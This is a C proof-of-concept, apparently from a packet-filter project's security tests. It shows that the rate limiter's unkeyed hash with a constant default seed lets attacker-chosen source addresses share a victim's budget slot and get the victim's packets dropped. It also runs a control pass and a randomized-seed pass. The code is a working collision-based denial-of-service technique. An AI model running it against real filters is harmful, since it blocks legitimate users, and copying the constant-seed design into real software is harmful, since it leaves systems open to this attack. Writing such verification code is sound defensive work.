/* PoC (host emulation of the REAL packet path): the L1 per-source budget slot is chosen by idx_src(), an UNKEYED splitmix64
 * finalizer with a constant default seed. An attacker who knows the code can pick source addresses that land in the same
 * slot as a chosen victim (Crosby & Wallach, "Denial of Service via Algorithmic Complexity Attacks", USENIX Security 2003:
 * collisions are cheap to compute for non-cryptographic hashes) and use up the victim's shared GCRA slot with few packets.
 * This prints a measurement; it does not assert a pass/fail so it can be run on any build. Not a kernel test. */
#define SECURITY_HOST_NO_MAIN
#include "../security_host.c"

static int send_syn(__u32 src, unsigned sport, __u64 t)
{
	struct frame f; f_tcp(&f, src, PROT, sport, 443, 2, 123, 0, MAC_N1);
	return packet(&f, OUT_IF, t);
}

int main(void)
{
	initmaps();
	wire = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS | MAP_32BIT, -1, 0);
	assert(wire != MAP_FAILED);
	const unsigned NATT = 130;                      /* TCP L1u default (include/lapis_cfg.h): 50 pps, burst 100 */
	__u32 victim = ip4("203.0.114.7");
	for (int pass = 0; pass < 3; pass++) {
		struct lapis_cfg *c = reset();              /* NORMAL mode, enforce on */
		__u32 vidx = idx_src((__u64)victim, C_TCP, c->seed, 48) & 65535;
		__u32 att[256]; unsigned n = 0;
		/* pass 0: sources chosen to share the victim's slot; pass 1 (control): sources chosen to avoid it */
		for (__u32 i = 1; i < (1u << 24) && n < NATT; i++) {
			__u32 a = bpf_htonl(0x32000000u + i);   /* 50.0.0.0/8 */
			int same = (idx_src((__u64)a, C_TCP, c->seed, 48) & 65535) == vidx;
			if ((pass != 1) == same) att[n++] = a;
		}
		CHECK(n == NATT);
		int v0 = send_syn(victim, 40000, T0);       /* victim alone: expected PASS */
		c = reset();
		if (pass == 2) { c->seed = 0xC3A5F00Du; fixture_bundle(c); } /* target runs a random seed the attacker could not know */
		for (unsigned i = 0; i < NATT; i++) send_syn(att[i], 50000 + i, T0 + 1 + i);   /* ONE packet per attacker source */
		if (getenv("POC_DEBUG")) { __u32 k = METER_OFF_UNV + vidx; __u64 *t = lapis_meter_tat(bpf_map_lookup_elem(&meter_pool, &k)); printf("  vidx=%u tat[vidx]=%llu T0=%llu l1u T=%llu tau=%llu\n", vidx, (unsigned long long)*t, (unsigned long long)T0, (unsigned long long)c->l1u[C_TCP].T_ns, (unsigned long long)c->l1u[C_TCP].tau_ns); unsigned nz=0; for (k=0;k<65536;k++){ __u32 mk = METER_OFF_UNV + k; t=lapis_meter_tat(bpf_map_lookup_elem(&meter_pool,&mk)); nz+=*t!=0;} printf("  nonzero unv_bud slots=%u\n", nz); }
		int v1 = send_syn(victim, 40001, T0 + 100);
		if (getenv("POC_DEBUG")) for (unsigned w = 0; w < W_N; w++) if (why_count(C_TCP, w)) printf("  why[%u]=%llu\n", w, (unsigned long long)why_count(C_TCP, w));
		printf("%s: victim alone=%s | after %u single packets from %u distinct %s sources: victim=%s (W_DROP_L1=%llu)\n",
		       pass == 0 ? "SAME-SLOT (default seed known)" : pass == 1 ? "control (other slot)" : "same-slot computed for default seed, target seed random", v0 == XDP_PASS ? "PASS" : "DROP", NATT, NATT,
		       pass == 1 ? "non-colliding" : "slot-colliding (for the default seed)", v1 == XDP_PASS ? "PASS" : "DROP",
		       (unsigned long long)why_count(C_TCP, W_DROP_L1));
	}
	puts("note: cfg_defaults() keeps a constant seed (tests); the loaders now randomize it via cfg_seed_secret().");
	return 0;
}
